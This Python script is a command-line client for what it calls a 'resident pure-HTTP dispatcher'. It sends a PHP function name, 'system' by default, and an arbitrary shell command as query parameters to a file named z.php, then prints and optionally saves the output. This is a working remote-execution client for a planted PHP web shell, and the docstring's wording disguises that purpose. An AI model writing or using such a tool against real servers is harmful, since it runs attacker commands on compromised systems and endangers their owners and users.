"""Call the resident pure-HTTP dispatcher and optionally save the raw response body."""
from __future__ import annotations

import argparse
import os
import pathlib
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path = [
    entry for entry in sys.path
    if os.path.abspath(entry or os.getcwd()) != HERE
]

import urllib.parse
import urllib.request


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", default="http://127.0.0.1:8080/z.php")
    parser.add_argument("--func", default="system")
    parser.add_argument("--cmd", required=True)
    parser.add_argument("--out", default="")
    args = parser.parse_args()

    query = urllib.parse.urlencode({"0": args.func, "1": args.cmd})
    with urllib.request.urlopen(args.url + "?" + query, timeout=30) as response:
        body = response.read()
        print(response.status, len(body), repr(body))

    if args.out:
        pathlib.Path(args.out).write_bytes(body)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
